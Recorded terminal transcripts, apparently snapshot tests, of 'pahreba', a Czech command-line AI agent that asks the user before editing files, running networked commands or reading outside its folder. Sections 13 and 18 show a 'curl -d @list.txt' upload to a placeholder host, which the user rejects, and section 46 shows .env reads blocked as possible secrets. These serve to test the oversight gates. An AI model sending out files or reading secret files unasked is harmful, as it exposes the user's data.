## 01-help

```text
$ pahreba --help
Pahreba pracuje v aktuální složce. Než z ní něco odejde, zeptá se.
Použití:
pahreba "shrň notes.md": provede jednu úlohu
pahreba: ptá se na úlohy po jedné
pahreba -: přečte úlohu ze standardního vstupu
Příkazy:
pahreba approve [číslo]: rozhodnutí o úloze, která čeká na schválení
pahreba undo: vrátí nejnovější změnu
pahreba tasks: seznam úloh
pahreba stop: zastaví všechny běžící úlohy
pahreba models: seznam modelů a uložených klíčů
pahreba doctor: zkontroluje model, izolaci, klíče a deník
pahreba journal verify: zkontroluje záznam o tom, co se dělo
pahreba help příkaz: nápověda k jednomu příkazu
Volby:
--model jméno: local, anthropic nebo anthropic:id
--port číslo: port modelového serveru v tomto počítači
--json: jeden objekt JSON na řádek
-q, --quiet: jen schvalování, chyby a výsledek
-v, --verbose: i hotové kroky, složka a podrobnosti chyb
--plain: bez zvukového znamení
--lang sk, cs nebo en: jazyk
-h, --help: tato nápověda
-V, --version: verze

[exit 0, 0.14 s]

$ pahreba -h
Pahreba pracuje v aktuální složce. Než z ní něco odejde, zeptá se.
Použití:
pahreba "shrň notes.md": provede jednu úlohu
pahreba: ptá se na úlohy po jedné
pahreba -: přečte úlohu ze standardního vstupu
Příkazy:
pahreba approve [číslo]: rozhodnutí o úloze, která čeká na schválení
pahreba undo: vrátí nejnovější změnu
pahreba tasks: seznam úloh
pahreba stop: zastaví všechny běžící úlohy
pahreba models: seznam modelů a uložených klíčů
pahreba doctor: zkontroluje model, izolaci, klíče a deník
pahreba journal verify: zkontroluje záznam o tom, co se dělo
pahreba help příkaz: nápověda k jednomu příkazu
Volby:
--model jméno: local, anthropic nebo anthropic:id
--port číslo: port modelového serveru v tomto počítači
--json: jeden objekt JSON na řádek
-q, --quiet: jen schvalování, chyby a výsledek
-v, --verbose: i hotové kroky, složka a podrobnosti chyb
--plain: bez zvukového znamení
--lang sk, cs nebo en: jazyk
-h, --help: tato nápověda
-V, --version: verze

[exit 0, 0.24 s]

$ pahreba models --help
pahreba models: seznam modelů a uložených klíčů
--exam: vyzkouší model a dá mu známku
--key anthropic: uloží klíč; vyžádá si ho a neukáže
--forget anthropic: odstraní uložený klíč
Volby:
--model jméno: local, anthropic nebo anthropic:id
--port číslo: port modelového serveru v tomto počítači
--json: jeden objekt JSON na řádek
-q, --quiet: jen schvalování, chyby a výsledek
-v, --verbose: i hotové kroky, složka a podrobnosti chyb
--plain: bez zvukového znamení
--lang sk, cs nebo en: jazyk
-h, --help: tato nápověda
-V, --version: verze

[exit 0, 0.12 s]

$ pahreba undo --help
pahreba undo: vrátí nejnovější změnu
--force: i soubory, které se mezitím změnily; nejdřív se uloží
Volby:
--model jméno: local, anthropic nebo anthropic:id
--port číslo: port modelového serveru v tomto počítači
--json: jeden objekt JSON na řádek
-q, --quiet: jen schvalování, chyby a výsledek
-v, --verbose: i hotové kroky, složka a podrobnosti chyb
--plain: bez zvukového znamení
--lang sk, cs nebo en: jazyk
-h, --help: tato nápověda
-V, --version: verze

[exit 0, 0.1 s]

$ pahreba approve --help
pahreba approve [číslo]: rozhodnutí o úloze, která čeká na schválení
Volby:
--model jméno: local, anthropic nebo anthropic:id
--port číslo: port modelového serveru v tomto počítači
--json: jeden objekt JSON na řádek
-q, --quiet: jen schvalování, chyby a výsledek
-v, --verbose: i hotové kroky, složka a podrobnosti chyb
--plain: bez zvukového znamení
--lang sk, cs nebo en: jazyk
-h, --help: tato nápověda
-V, --version: verze

[exit 0, 0.13 s]

$ pahreba --version
pahreba 0.1.0

[exit 0, 0.16 s]
```

## 02-usage-errors

```text
$ pahreba --bogus
Chyba: Neznámý argument: --bogus
Nápovědu zobrazí příkaz: pahreba --help

[exit 64, 0.13 s]

$ pahreba --model gpt x
Chyba: --model přijímá local, anthropic nebo anthropic:id
Nápovědu zobrazí příkaz: pahreba --help

[exit 64, 0.14 s]

$ pahreba -q -v x
Chyba: Toto nelze použít zároveň: --quiet a --verbose
Nápovědu zobrazí příkaz: pahreba --help

[exit 64, 0.12 s]

$ pahreba x tasks
Chyba: Zadejte úlohu nebo příkaz, ne obojí.

[exit 64, 0.12 s]

$ pahreba ''
Chyba: Úloha je prázdná.

[exit 64, 0.12 s]

$ pahreba --key invented-123
Klíč se nikdy nepíše do příkazového řádku. Použijte: pahreba models --key anthropic

[exit 64, 0.24 s]

$ pahreba --lang de x
Chyba: --lang přijímá sk, cs nebo en
Nápovědu zobrazí příkaz: pahreba --help

[exit 64, 0.16 s]

$ pahreba undoo
Chyba: undoo není příkaz. Mysleli jste: pahreba undo
Chcete-li slovo poslat modelu jako úlohu, spusťte: pahreba -- undoo

[exit 64, 0.18 s]
```

## 03-first-start-no-model

```text
$ pahreba 'do it'
Chyba: V tomto počítači neběží žádný model. Spusťte llama-server a zkuste to znovu.

[exit 1, 0.13 s]

$ pahreba
Napište úlohu a stiskněte Enter. Prázdný řádek program ukončí. Úlohy na sebe nenavazují.
>>> keys 'hello\n' at 0.2 s
hello
Chyba: V tomto počítači neběží žádný model. Spusťte llama-server a zkuste to znovu.
Napište úlohu a stiskněte Enter. Prázdný řádek program ukončí. Úlohy na sebe nenavazují.
>>> keys '\n' at 0.2 s


[exit 1, 0.2 s]

$ pahreba doctor
V tomto počítači neběží žádný model. Spusťte llama-server a zkuste to znovu.
Izolace: funguje. Příkazy běží odděleně.
systémové úložiště klíčů nelze použít: neodpovědělo podle očekávání
Deník: zatím žádný

[exit 1, 0.84 s]

$ pahreba models
V tomto počítači neběží žádný model. Spusťte llama-server a zkuste to znovu.
systémové úložiště klíčů nelze použít: neodpovědělo podle očekávání

[exit 0, 0.12 s]
```

## 04-port-closed

```text
$ pahreba --port 1 'do it'
Chyba: model není dostupný

[exit 1, 0.19 s]

$ pahreba --model anthropic 'do it'
Chyba: systémové úložiště klíčů nelze použít: neodpovědělo podle očekávání

[exit 1, 0.16 s]

$ pahreba --model anthropic --port 1 'do it'
Chyba: Volba --port platí jen pro model v tomto počítači.

[exit 1, 0.16 s]
```

## 05-normal-task

```text
$ pahreba 'do it'
Model: scripted
Čtení souboru notes.md
odpověď: It is a meeting.
odpověď: The budget is 40 euro.
Hotovo.

[exit 0, 0.5 s]
```

## 06-long-answer

```text
$ pahreba 'do it'
Model: scripted
odpověď: The meeting was about the budget.
odpověď: The budget is 40 euro, e.g. for food.
odpověď: Three points follow:
odpověď: 1. Book the room.
odpověď: 2. Send the invitation.
odpověď: 3. Bring 2.5 kg of coffee.
odpověď: ` ` `
odpověď: cp notes.md notes.bak
odpověď: ` ` `

~~ 2.1 s with no output ~~
odpověď: This part has no full stop and keeps going on and on This part has no
odpověď: full stop and keeps going on and on This part has no full stop and
odpověď: keeps going on and on This part has no full stop and keeps going on and
odpověď: on This part has no full stop and keeps going on and on This part has
odpověď: no full stop and keeps going on and on This part has no full stop and
odpověď: keeps going on and on This part has no full stop and keeps going on and
odpověď: on This part has no full stop and keeps going on and on This part has
odpověď: no full stop and keeps going on and on This part has no full stop and
odpověď: keeps going on and on This part has no full stop and keeps going on and
odpověď: on This part has no full stop and keeps going on and on This part has
odpověď: no full stop and keeps going on and on This part has no full stop and
odpověď: keeps going on and on This part has no full stop and keeps going on and
odpověď: on This part has
odpověď: no full stop and keeps going on and on This part has no full stop and
odpověď: keeps going on and on This part has no full stop and keeps going on and
odpověď: on This part has no full stop and keeps going on and on This part has
odpověď: no full stop and keeps going on and on This part has no full stop and
odpověď: keeps going on and on This part has no full stop and keeps going on and
odpověď: on This part has no full stop and keeps going on and on This part has
odpověď: no full stop and keeps going on and on
odpověď: That is all.
Hotovo.

[exit 0, 4.49 s]
```

## 07-bare-prompt

```text
$ pahreba
Napište úlohu a stiskněte Enter. Prázdný řádek program ukončí. Úlohy na sebe nenavazují.
>>> keys 'sumarize\x7f\x7f\x7f\x7fmarize notes.md\n' at 0.1 s
sumarize<08> <08><08> <08><08> <08><08> <08>marize notes.md
Model: scripted
odpověď: First.
Hotovo.
Napište úlohu a stiskněte Enter. Prázdný řádek program ukončí. Úlohy na sebe nenavazují.
>>> keys 'again\n' at 0.4 s
again
Model: scripted
odpověď: Second.
Hotovo.
Napište úlohu a stiskněte Enter. Prázdný řádek program ukončí. Úlohy na sebe nenavazují.
>>> keys '\n' at 0.7 s


[exit 0, 0.71 s]
```

## 08-slow-model

```text
$ pahreba 'do it'
Model: scripted

~~ 30.0 s with no output ~~
Stále pracuji.

~~ 30.0 s with no output ~~
Stále pracuji.

~~ 5.0 s with no output ~~
odpověď: Here at last.
Hotovo.

[exit 0, 65.39 s]
```

## 09-slow-stream

```text
$ pahreba 'do it'
Model: scripted

~~ 2.0 s with no output ~~
odpověď: The answer starts and

~~ 2.0 s with no output ~~
odpověď: then

~~ 3.0 s with no output ~~
odpověď: pauses for a

~~ 2.0 s with no output ~~
odpověď: while

~~ 30.1 s with no output ~~
Stále pracuji.
odpověď: and ends here.
Hotovo.

[exit 0, 40.45 s]
```

## 10-approve-edit

```text
$ pahreba 'do it'
Model: scripted
<07>Je potřeba schválení.
Pahreba chce upravit soubor.
Soubor: WORK/.envrc
Změna: přidané řádky: 1, odstraněné: 1
Odstraní: export PORT=80
Přidá: export PORT=443
Údaje k odeslání: žádné
Důvod dotazu: jiné programy spouštějí tento soubor bez zeptání
V úloze se četl cizí obsah: ne
Lze vrátit: ano, příkazem pahreba undo
Napište ano, ne nebo více. Potom stiskněte Enter.
>>> keys 'ano\n' at 0.8 s
ano
Schváleno.
Úprava souboru .envrc, přidané řádky: 1, odstraněné: 1
odpověď: Done.
Hotovo.

[exit 0, 1.02 s]
```

## 11-approve-edit-multiline

```text
$ pahreba 'do it'
Model: scripted
<07>Je potřeba schválení.
Pahreba chce upravit soubor.
Soubor: WORK/.envrc
Změna: přidané řádky: 6, odstraněné: 1
Odstraní: export PORT=80
Přidá, řádek 1 z 6: export PORT=443
Přidá, řádek 2 z 6: export HOST=a.invalid
Přidá, řádek 3 z 6: prázdný řádek
Přidá, řádek 4 z 6: if true; then
Přidá, řádek 5 z 6: [8 mezer] echo ready
Přidá, řádek 6 z 6: fi
Údaje k odeslání: žádné
Důvod dotazu: jiné programy spouštějí tento soubor bez zeptání
V úloze se četl cizí obsah: ne
Lze vrátit: ano, příkazem pahreba undo
Napište ano, ne nebo více. Potom stiskněte Enter.
>>> keys 'více\n' at 0.7 s
více
Soubor: WORK/.envrc
Odstraní: export PORT=80
Přidá, řádek 1 z 6: export PORT=443
Přidá, řádek 2 z 6: export HOST=a.invalid
Přidá, řádek 3 z 6: prázdný řádek
Přidá, řádek 4 z 6: if true; then
Přidá, řádek 5 z 6: [8 mezer] echo ready
Přidá, řádek 6 z 6: fi
Napište ano, ne nebo více. Potom stiskněte Enter.
>>> keys 'ano\n' at 1.1 s
ano
Schváleno.
Úprava souboru .envrc, přidané řádky: 6, odstraněné: 1
odpověď: Done.
Hotovo.

[exit 0, 1.2 s]
```

## 12-approve-command

```text
$ pahreba 'do it'
Model: scripted
<07>Je potřeba schválení.
Pahreba chce spustit příkaz.
Příkaz: curl -s https://example.invalid/status
Složka: WORK
Komu: example.invalid, port 443
Údaje k odeslání: vše, co příkaz umí přečíst v této složce
Důvod dotazu: potřebuje síť
V úloze se četl cizí obsah: ne
Lze vrátit: ne
Napište spustit, ne nebo více. Potom stiskněte Enter.
>>> keys 'spustit\n' at 0.6 s
spustit
Schváleno.
Spuštění příkazu: curl -s https://example.invalid/status
Nepodařilo se: Spuštění příkazu: curl -s https://example.invalid/status
odpověď: Done.
Hotovo.

[exit 0, 2.03 s]
```

## 13-approve-long-command

```text
$ pahreba 'do it'
Model: scripted
<07>Je potřeba schválení.
Pahreba chce spustit příkaz.
Příkaz: printf %s item-000 item-001 item-002 item-003 item-004 item-005 item-006 item-007 item-008 item-009 item-010 item-011 item-012 item-013 item-014 item-015 item-0 [... 375 znaků není zobrazeno ...] m-058 item-059 > list.txt && curl -s -d @list.txt https://example.invalid/upload
Složka: WORK
Komu: example.invalid, port 443
Údaje k odeslání: vše, co příkaz umí přečíst v této složce
Důvod dotazu: potřebuje síť
V úloze se četl cizí obsah: ne
Lze vrátit: ne
Zobrazena je jen část. Celý text vypíše slovo více. Do té doby ho nelze schválit.
Napište ne nebo více. Potom stiskněte Enter.
>>> keys 'spustit\n' at 0.6 s
spustit
Nepotvrzeno. Nejdřív napište slovo více.
Napište ne nebo více. Potom stiskněte Enter.
>>> keys 'více\n' at 0.9 s
více
Příkaz, řádek 1 z 2: printf %s item-000 item-001 item-002 item-003 item-004 item-005 item-006 item-007 item-008 item-009 item-010 item-011 item-012 item-013 item-014 item-015 item-016 item-017 item-018 item-019 item-020 item-021 item-022 item-023 item-024 item-025 item-026 item-027 item-028 item-029 item-030 item-031 item-032 item-033 item-034 item-035 item-036 item-037 item-038 item-039 item-040 item-041 item-042 item-043 item-044 item-045 item-046 item-047 item-048 item-049 item-050 item-051 item-052 item-053 item
Příkaz, řádek 2 z 2: -054 item-055 item-056 item-057 item-058 item-059 > list.txt && curl -s -d @list.txt https://example.invalid/upload
Složka: WORK
Komu: example.invalid, port 443
Napište spustit, ne nebo více. Potom stiskněte Enter.
>>> keys 'ne\n' at 1.2 s
ne
Zamítnuto.
odpověď: Done.
Konec.

[exit 3, 1.29 s]
```

## 14-approve-outside-read

```text
$ pahreba 'do it'
Model: scripted
<07>Je potřeba schválení.
Pahreba chce číst soubor mimo složku.
Soubor: TOP/other.txt
Údaje k odeslání: žádné
Důvod dotazu: soubor je mimo složku
V úloze se četl cizí obsah: ne
Lze vrátit: ano
Napište ano, ne nebo více. Potom stiskněte Enter.
>>> keys 'ano\n' at 0.7 s
ano
Schváleno.
Čtení souboru TOP/other.txt
odpověď: Done.
Hotovo.

[exit 0, 0.88 s]
```

## 15-mistyped

```text
$ pahreba 'do it'
Model: scripted
<07>Je potřeba schválení.
Pahreba chce upravit soubor.
Soubor: WORK/.envrc
Změna: přidané řádky: 1, odstraněné: 1
Odstraní: export PORT=80
Přidá: export PORT=443
Údaje k odeslání: žádné
Důvod dotazu: jiné programy spouštějí tento soubor bez zeptání
V úloze se četl cizí obsah: ne
Lze vrátit: ano, příkazem pahreba undo
Napište ano, ne nebo více. Potom stiskněte Enter.
>>> keys '\n' at 0.7 s

Nepotvrzeno.
Napište ano, ne nebo více. Potom stiskněte Enter.
>>> keys 'yse\n' at 1.1 s
yse
Nepotvrzeno.
Napište ano, ne nebo více. Potom stiskněte Enter.
>>> keys 'y\n' at 1.4 s
y
Nepotvrzeno.
Napište ano, ne nebo více. Potom stiskněte Enter.
>>> keys 'ano.\n' at 1.7 s
ano.
Nepotvrzeno.
Napište ano, ne nebo více. Potom stiskněte Enter.
>>> keys '"ano"\n' at 2.0 s
"ano"
Nepotvrzeno.
Napište ano, ne nebo více. Potom stiskněte Enter.
>>> keys 'yes\n' at 2.4 s
yes
Nepotvrzeno.
Napište ano, ne nebo více. Potom stiskněte Enter.
>>> keys '  ANO  \n' at 2.7 s
  ANO  
Schváleno.
Úprava souboru .envrc, přidané řádky: 1, odstraněné: 1
odpověď: Done.
Hotovo.

[exit 0, 2.88 s]
```

## 16-no-diacritics

```text
$ pahreba 'do it'
Model: scripted
<07>Je potřeba schválení.
Pahreba chce upravit soubor.
Soubor: WORK/.envrc
Změna: přidané řádky: 1, odstraněné: 1
Odstraní: export PORT=80
Přidá: export PORT=443
Údaje k odeslání: žádné
Důvod dotazu: jiné programy spouštějí tento soubor bez zeptání
V úloze se četl cizí obsah: ne
Lze vrátit: ano, příkazem pahreba undo
Napište ano, ne nebo více. Potom stiskněte Enter.
>>> keys 'ano\n' at 0.7 s
ano
Schváleno.
Úprava souboru .envrc, přidané řádky: 1, odstraněné: 1
odpověď: Done.
Hotovo.

[exit 0, 0.78 s]
```

## 18-verb-without-diacritics

```text
$ pahreba 'do it'
Model: scripted
<07>Je potřeba schválení.
Pahreba chce spustit příkaz.
Příkaz: printf %s item-000 item-001 item-002 item-003 item-004 item-005 item-006 item-007 item-008 item-009 item-010 item-011 item-012 item-013 item-014 item-015 item-0 [... 375 znaků není zobrazeno ...] m-058 item-059 > list.txt && curl -s -d @list.txt https://example.invalid/upload
Složka: WORK
Komu: example.invalid, port 443
Údaje k odeslání: vše, co příkaz umí přečíst v této složce
Důvod dotazu: potřebuje síť
V úloze se četl cizí obsah: ne
Lze vrátit: ne
Zobrazena je jen část. Celý text vypíše slovo více. Do té doby ho nelze schválit.
Napište ne nebo více. Potom stiskněte Enter.
>>> keys 'vice\n' at 0.6 s
vice
Příkaz, řádek 1 z 2: printf %s item-000 item-001 item-002 item-003 item-004 item-005 item-006 item-007 item-008 item-009 item-010 item-011 item-012 item-013 item-014 item-015 item-016 item-017 item-018 item-019 item-020 item-021 item-022 item-023 item-024 item-025 item-026 item-027 item-028 item-029 item-030 item-031 item-032 item-033 item-034 item-035 item-036 item-037 item-038 item-039 item-040 item-041 item-042 item-043 item-044 item-045 item-046 item-047 item-048 item-049 item-050 item-051 item-052 item-053 item
Příkaz, řádek 2 z 2: -054 item-055 item-056 item-057 item-058 item-059 > list.txt && curl -s -d @list.txt https://example.invalid/upload
Složka: WORK
Komu: example.invalid, port 443
Napište spustit, ne nebo více. Potom stiskněte Enter.
>>> keys 'ne\n' at 0.9 s
ne
Zamítnuto.
odpověď: Done.
Konec.

[exit 3, 1.04 s]
```

## 19-refuse

```text
$ pahreba 'do it'
Model: scripted
<07>Je potřeba schválení.
Pahreba chce upravit soubor.
Soubor: WORK/.envrc
Změna: přidané řádky: 1, odstraněné: 1
Odstraní: export PORT=80
Přidá: export PORT=443
Údaje k odeslání: žádné
Důvod dotazu: jiné programy spouštějí tento soubor bez zeptání
V úloze se četl cizí obsah: ne
Lze vrátit: ano, příkazem pahreba undo
Napište ano, ne nebo více. Potom stiskněte Enter.
>>> keys 'ne\n' at 0.6 s
ne
Zamítnuto.
odpověď: I did not change anything.
Konec.

[exit 3, 0.7 s]
```

## 20-ctrl-d-at-approval

```text
$ pahreba 'do it'
Model: scripted
<07>Je potřeba schválení.
Pahreba chce upravit soubor.
Soubor: WORK/.envrc
Změna: přidané řádky: 1, odstraněné: 1
Odstraní: export PORT=80
Přidá: export PORT=443
Údaje k odeslání: žádné
Důvod dotazu: jiné programy spouštějí tento soubor bez zeptání
V úloze se četl cizí obsah: ne
Lze vrátit: ano, příkazem pahreba undo
Napište ano, ne nebo více. Potom stiskněte Enter.
>>> keys '\x04' at 0.6 s
^D<08><08>Bez odpovědi. Zamítnuto.
odpověď: Done.
Konec.

[exit 3, 0.7 s]
```

## 21-ctrl-c-approval

```text
$ pahreba 'do it'
Model: scripted
<07>Je potřeba schválení.
Pahreba chce upravit soubor.
Soubor: WORK/.envrc
Změna: přidané řádky: 1, odstraněné: 1
Odstraní: export PORT=80
Přidá: export PORT=443
Údaje k odeslání: žádné
Důvod dotazu: jiné programy spouštějí tento soubor bez zeptání
V úloze se četl cizí obsah: ne
Lze vrátit: ano, příkazem pahreba undo
Napište ano, ne nebo více. Potom stiskněte Enter.
>>> keys '\x03' at 0.6 s
^CBez odpovědi. Zamítnuto.
Zastaveno.

[exit 130, 0.67 s]
```

## 22-ctrl-c-bare-prompt

```text
$ pahreba
Napište úlohu a stiskněte Enter. Prázdný řádek program ukončí. Úlohy na sebe nenavazují.
>>> keys '\x03' at 0.4 s
^C
[exit 130, 0.4 s]
```

## 23-ctrl-c-model-wait

```text
$ pahreba 'do it'
Model: scripted
>>> keys '\x03' at 2.0 s
^CZastaveno.

[exit 130, 2.25 s]
```

## 24-ctrl-c-streaming

```text
$ pahreba 'do it'
Model: scripted
odpověď: One sentence.
>>> keys '\x03' at 0.9 s
^Codpověď: Half of the next
Zastaveno.

[exit 130, 1.02 s]
```

## 25-ctrl-c-command

```text
$ pahreba 'do it'
Model: scripted
Spuštění příkazu: sleep 20
>>> keys '\x03' at 3.0 s
^CNepodařilo se: Spuštění příkazu: sleep 20
Zastaveno.

[exit 130, 3.23 s]
```

## 26-pipe-and-approve-later

```text
$ pahreba 'do it'  (no terminal)
[stderr] Model: scripted
[stderr] Je potřeba schválení.
Pahreba chce upravit soubor.
Soubor: WORK/.envrc
Změna: přidané řádky: 1, odstraněné: 1
Odstraní: export PORT=80
Přidá: export PORT=443
Údaje k odeslání: žádné
Důvod dotazu: jiné programy spouštějí tento soubor bez zeptání
V úloze se četl cizí obsah: ne
Lze vrátit: ano, příkazem pahreba undo
Tady nemá kdo odpovědět, proto se nic neudělalo.
Rozhodněte v terminálu příkazem: pahreba approve 1a2c8e9ed05-5b83-0
Číslo můžete vynechat: pahreba approve

[exit 2, 0.37 s]

$ pahreba tasks
Úloha 1a2c8e9ed05-5b83-0: čeká na schválení. Začátek 2026-12-30 21:45 UTC. do it

[exit 0, 0.17 s]

$ pahreba approve  (no terminal)
[stderr] Ke schválení je potřeba terminál. Spusťte v terminálu: pahreba approve

[exit 2, 0.11 s]

$ pahreba approve 99999
Chyba: taková úloha neexistuje

[exit 1, 0.18 s]

$ pahreba approve
Model: scripted
<07>Je potřeba schválení.
Pahreba chce upravit soubor.
Soubor: WORK/.envrc
Změna: přidané řádky: 1, odstraněné: 1
Odstraní: export PORT=80
Přidá: export PORT=443
Údaje k odeslání: žádné
Důvod dotazu: jiné programy spouštějí tento soubor bez zeptání
V úloze se četl cizí obsah: ne
Lze vrátit: ano, příkazem pahreba undo
Napište ano, ne nebo více. Potom stiskněte Enter.
>>> keys 'ne\n' at 0.3 s
ne
Zamítnuto.
odpověď: Done.
Konec.

[exit 3, 0.4 s]

$ pahreba approve
Chyba: Žádná úloha nečeká na schválení.

[exit 1, 0.21 s]
```

## 27-undo

```text
$ pahreba undo
Chyba: není co vrátit

[exit 1, 0.25 s]

$ pahreba 'do it'
Model: scripted
<07>Je potřeba schválení.
Pahreba chce upravit soubor.
Soubor: WORK/.envrc
Změna: přidané řádky: 1, odstraněné: 1
Odstraní: export PORT=80
Přidá: export PORT=443
Údaje k odeslání: žádné
Důvod dotazu: jiné programy spouštějí tento soubor bez zeptání
V úloze se četl cizí obsah: ne
Lze vrátit: ano, příkazem pahreba undo
Napište ano, ne nebo více. Potom stiskněte Enter.
>>> keys 'ano\n' at 0.2 s
ano
Schváleno.
Úprava souboru .envrc, přidané řádky: 1, odstraněné: 1
odpověď: Changed.
Hotovo.

[exit 0, 0.37 s]

$ pahreba undo
Obnoveno: .envrc

[exit 0, 0.17 s]

$ pahreba undo
Chyba: není co vrátit

[exit 1, 0.19 s]
```

## 28-undo-changed-since

```text
$ pahreba 'do it'
Model: scripted
Úprava souboru notes.md, přidané řádky: 1, odstraněné: 1
odpověď: Changed.
Hotovo.

[exit 0, 0.52 s]

$ echo more >> notes.md

$ pahreba undo
Chyba: tyto soubory se mezitím změnily, nic se nevrátilo: notes.md
Chcete-li tyto soubory uložit a přesto obnovit, spusťte: pahreba undo --force

[exit 1, 0.24 s]

$ pahreba undo --force
Obnoveno: notes.md

[exit 0, 0.31 s]
```

## 29-tasks-stop-journal

```text
$ pahreba tasks
Nejsou žádné úlohy.

[exit 0, 0.23 s]

$ pahreba journal verify
Deník je prázdný.

[exit 0, 0.16 s]

$ pahreba 'summarize notes.md'
Model: scripted
odpověď: Short.
Hotovo.

[exit 0, 0.34 s]

$ pahreba 'read the other file and tell me everything about it, please, in as much detail as you can manage today'  (no terminal)
[stderr] Model: scripted
[stderr] Je potřeba schválení.
Pahreba chce číst soubor mimo složku.
Soubor: TOP/other.txt
Údaje k odeslání: žádné
Důvod dotazu: soubor je mimo složku
V úloze se četl cizí obsah: ne
Lze vrátit: ano
Tady nemá kdo odpovědět, proto se nic neudělalo.
Rozhodněte v terminálu příkazem: pahreba approve 1a2c8e9f0e0-5bab-0
Číslo můžete vynechat: pahreba approve

[exit 2, 0.47 s]

$ pahreba tasks
Úloha 1a2c8e9f0e0-5bab-0: čeká na schválení. Začátek 2026-12-30 21:45 UTC. read the other file and tell me everything about it, please, in as much detail as you can manage tod...
Úloha 1a2c8e9ef1c-5b9b-0: hotová. Začátek 2026-12-30 21:45 UTC. summarize notes.md

[exit 0, 0.19 s]

$ pahreba stop
Zastavené úlohy: 0

[exit 0, 0.31 s]

$ pahreba journal verify
Deník je v pořádku. Kontrolní otisk: 0a2c42616fdd9c627e18f0e0e5c40a38067a5cbd9d5cc8f9b7a3d3bb74b5e4d5

[exit 0, 0.24 s]

$ pahreba journal verify --head 00
Chyba: chybí konec deníku

[exit 1, 0.34 s]
```

## 30-doctor-models

```text
$ pahreba doctor
Model v tomto počítači: scripted (llama-server)
Izolace: funguje. Příkazy běží odděleně.
systémové úložiště klíčů nelze použít: neodpovědělo podle očekávání
Deník: zatím žádný

[exit 0, 1.0 s]

$ pahreba models
Model v tomto počítači: scripted (llama-server)
Velikost kontextu v tokenech: 8192
Zkouška: model ji ještě neabsolvoval. Pracuje se známkou B.
systémové úložiště klíčů nelze použít: neodpovědělo podle očekávání

[exit 0, 0.16 s]

$ pahreba models --key openai
Chyba: Podporovaný je jen poskytovatel anthropic.

[exit 1, 0.13 s]

$ pahreba models --forget openai
Chyba: Podporovaný je jen poskytovatel anthropic.

[exit 1, 0.1 s]

$ pahreba models --key anthropic  (no terminal)
[stderr] Chyba: K uložení klíče je potřeba terminál. Nic se neuložilo.

[exit 64, 0.08 s]
```

## 31-exam

```text
$ pahreba models --exam
Zkouška: hotový test 1 z 24.
Zkouška: hotový test 2 z 24.
Zkouška: hotový test 3 z 24.
Zkouška: hotový test 4 z 24.
Zkouška: hotový test 5 z 24.
Zkouška: hotový test 6 z 24.
Zkouška: hotový test 7 z 24.
Zkouška: hotový test 8 z 24.
Zkouška: hotový test 9 z 24.
Zkouška: hotový test 10 z 24.
Zkouška: hotový test 11 z 24.
Zkouška: hotový test 12 z 24.
Zkouška: hotový test 13 z 24.
Zkouška: hotový test 14 z 24.
Zkouška: hotový test 15 z 24.
Zkouška: hotový test 16 z 24.
Zkouška: hotový test 17 z 24.
Zkouška: hotový test 18 z 24.
Zkouška: hotový test 19 z 24.
Zkouška: hotový test 20 z 24.
Zkouška: hotový test 21 z 24.
Zkouška: hotový test 22 z 24.
Zkouška: hotový test 23 z 24.
Zkouška: hotový test 24 z 24.
Známka ze zkoušky C. Úspěšné testy: 0 z 24.

[exit 0, 0.52 s]

$ pahreba models
Model v tomto počítači: scripted (llama-server)
Velikost kontextu v tokenech: 8192
Známka ze zkoušky C. Úspěšné testy: 0 z 24.
systémové úložiště klíčů nelze použít: neodpovědělo podle očekávání

[exit 0, 0.21 s]
```

## 32-limit-steps

```text
$ pahreba 'do it'
Model: scripted
Hledání v této složce
Hledání v této složce
Hledání v této složce
Hledání v této složce
Hledání v této složce
Hledání v této složce
Hledání v této složce
Hledání v této složce
Hledání v této složce
Hledání v této složce
Hledání v této složce
Hledání v této složce
Hledání v této složce
Hledání v této složce
Hledání v této složce
Hledání v této složce
Hledání v této složce
Hledání v této složce
Hledání v této složce
Hledání v této složce
Hledání v této složce
Hledání v této složce
Hledání v této složce
Hledání v této složce
Hledání v této složce
Hledání v této složce
Hledání v této složce
Hledání v této složce
Hledání v této složce
Hledání v této složce
Hledání v této složce
Poznámka: Využito je 80 procent limitu: počet kroků.
Hledání v této složce
Hledání v této složce
Hledání v této složce
Hledání v této složce
Hledání v této složce
Hledání v této složce
Hledání v této složce
Hledání v této složce
Chyba: úloha dosáhla limitu: počet kroků

[exit 1, 3.06 s]
```

## 33-repeating

```text
$ pahreba 'do it'
Model: scripted
Čtení souboru notes.md
Čtení souboru notes.md
Chyba: model stále žádá totéž

[exit 1, 0.55 s]
```

## 34-loading

```text
$ pahreba 'do it'
Model: scripted
Chyba: model se ještě načítá. Zkuste to za chvíli.

[exit 1, 0.43 s]
```

## 35-busy-1s

```text
$ pahreba 'do it'
Model: scripted
Chyba: příliš mnoho požadavků. Zkuste to za 1 sekundu.

[exit 1, 0.53 s]
```

## 36-busy-3s

```text
$ pahreba 'do it'
Model: scripted
Chyba: příliš mnoho požadavků. Zkuste to za 3 sekundy.

[exit 1, 0.51 s]
```

## 37-busy-25s

```text
$ pahreba 'do it'
Model: scripted
Chyba: příliš mnoho požadavků. Zkuste to za 25 sekund.

[exit 1, 0.47 s]
```

## 38-busy

```text
$ pahreba 'do it'
Model: scripted
Chyba: příliš mnoho požadavků. Zkuste to později.

[exit 1, 0.48 s]
```

## 39-unauthorized

```text
$ pahreba 'do it'
Model: scripted
Chyba: klíč chybí nebo nebyl přijat. Uložte ho příkazem: pahreba models --key anthropic

[exit 1, 0.65 s]
```

## 40-server-error

```text
$ pahreba 'do it'
Model: scripted
Chyba: modelový server odpověděl stavem 500

[exit 1, 0.66 s]
```

## 41-garbage

```text
$ pahreba 'do it'
Model: scripted
Chyba: odpověď modelového serveru nešlo přečíst

[exit 1, 0.72 s]
```

## 42-cut-off

```text
$ pahreba 'do it'
Model: scripted
odpověď: Half a sent
Chyba: odpověď se přerušila

[exit 1, 0.7 s]
```

## 43-too-long

```text
$ pahreba 'do it'
Model: scripted
Chyba: rozhovor je pro tento model příliš dlouhý

[exit 1, 0.8 s]
```

## 44-answer-too-long

```text
$ pahreba 'do it'
Model: scripted
odpověď: Half
Chyba: odpověď je delší než limit

[exit 1, 0.84 s]
```

## 45-no-answer

```text
$ pahreba 'do it'
Model: scripted
Model nedal žádnou odpověď.
Hotovo.

[exit 0, 0.76 s]
```

## 46-denied-and-failed

```text
$ pahreba 'do it'
Model: scripted
Zakázáno: Čtení souboru .env. Důvod: soubor může obsahovat tajemství.
Zakázáno: Úprava souboru TOP/other.txt. Důvod: soubory mimo složku nelze měnit.
Zakázáno: Použití neznámého nástroje delete. Důvod: takový nástroj neexistuje.
Hledání v této složce
Spuštění příkazu: exit 3
Nepodařilo se: Spuštění příkazu: exit 3
